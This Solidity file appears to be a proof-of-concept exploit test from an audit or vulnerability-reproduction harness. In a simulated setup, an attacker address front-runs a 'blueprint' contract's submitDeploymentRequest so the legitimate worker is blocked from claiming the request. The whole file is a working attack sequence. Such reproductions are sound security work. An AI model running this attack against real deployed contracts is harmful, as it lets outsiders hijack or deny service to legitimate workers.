// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        address legitWorker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        mockToken.mint(victim, 200e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 200e18);

        bytes32 projectA = keccak256("projectA");
        vm.prank(victim);
        bytes32 reqA = blueprint.createAgentWithToken(
            projectA, "proposalA", address(0), "server", address(mockToken)
        );

        bytes32 projectB = keccak256("projectB");
        vm.prank(victim);
        bytes32 reqB = blueprint.createAgentWithToken(
            projectB, "proposalB", address(0), "server", address(mockToken)
        );

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, reqA
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker should claim before attack");

        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, reqB
        );
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(dataB);
        assertTrue(ok, "attacker claim failed");

        vm.prank(legitWorker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker should be blocked after attack");
    }
}
